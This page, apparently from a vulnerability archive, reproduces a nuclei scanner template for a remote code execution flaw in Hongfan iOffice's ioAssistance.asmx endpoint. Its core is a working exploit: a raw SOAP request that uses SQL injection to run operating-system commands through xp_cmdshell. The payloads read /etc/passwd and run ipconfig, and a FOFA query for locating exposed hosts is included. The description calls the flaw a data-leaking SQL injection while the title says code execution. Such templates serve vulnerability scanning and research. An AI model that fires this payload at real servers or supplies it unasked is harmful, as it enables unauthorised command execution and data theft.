---
title: 'hongfan-ioffice-rce: Hongfan OA ioAssistance.asmx - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hongfan iOffice
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-rce.yaml
biupoc_url: https://poc.biu.life/ti/SLujKk8CSRL985etxosA4SnL13Zl5cXo-wGZLoa5jiZsk2xxcIFDGCaknOQfi6kIG7vUlwweTIri8e-6-_tl0SS2noYZWMFiqAp1fceAEMY4rbtuS5yeak_wdA5Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-rce.yaml
- https://s4e.io/tools/hongfan-oa-ioassistance-asmx-remote-code-execution
- https://github.com/D2550/ioffice_exp
- https://cn-sec.com/archives/2267009.html
- https://vuldb.com/?id.300594
---

# hongfan-ioffice-rce: Hongfan OA ioAssistance.asmx - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SLujKk8CSRL985etxosA4SnL13Zl5cXo-wGZLoa5jiZsk2xxcIFDGCaknOQfi6kIG7vUlwweTIri8e-6-_tl0SS2noYZWMFiqAp1fceAEMY4rbtuS5yeak_wdA5Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hongfan iOffice
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in Hongfan iOffice 10 Hospital Edition, which can be exploited by attackers to obtain sensitive database information.

## PoC

```yaml
id: hongfan-ioffice-rce

info:
  name: Hongfan OA ioAssistance.asmx - Remote Code Execution
  author: SleepingBag945
  severity: high
  description: |
    There is a SQL injection vulnerability in Hongfan iOffice 10 Hospital Edition, which can be exploited by attackers to obtain sensitive database information.
  reference:
    - https://github.com/FridaZhbk/pocscan/blob/main/%E7%BA%A2%E5%B8%86/oa%E7%BA%A2%E5%B8%86ioAssistance.asmx%E6%B3%A8%E5%85%A5RCE.py
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="红帆-ioffice"
  tags: hongfan,oa,sqli,vuln

http:
  - raw:
      - |
        POST /ioffice/prg/set/wss/ioAssistance.asmx HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=utf-8

        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
          <soap:Body>
            <GetLoginedEmpNoReadedInf xmlns="http://tempuri.org/">
              <sql>exec master.dbo.xp_cmdshell '{{command}}'</sql>
            </GetLoginedEmpNoReadedInf>
          </soap:Body>
        </soap:Envelope>

    payloads:
      command:
        - '/bin/bash -c "cat /etc/passwd"'
        - 'cmd /c ipconfig'

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "Windows IP"
          - "root:.*:0:0:"
        condition: or

      - type: word
        part: header
        words:
          - "text/xml"

      - type: status
        status:
          - 200
# digest: 4a0a004730450220250069b71ce4d69c71d646076730aaf294993ad034af4d8e4f795b199cf579d0022100fe92d183faacb0770502d7eb8493094f1c68e25bf6d66c6f201ee2064f9239a7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hongfan-ioffice-rce-hongfan-oa-ioassistance-asmx-remote-code-execution.yaml`](../../pocs/2025/2025_hongfan-ioffice-rce-hongfan-oa-ioassistance-asmx-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hongfan-ioffice-rce.yaml
- https://s4e.io/tools/hongfan-oa-ioassistance-asmx-remote-code-execution
- https://github.com/D2550/ioffice_exp
- https://cn-sec.com/archives/2267009.html
- https://vuldb.com/?id.300594
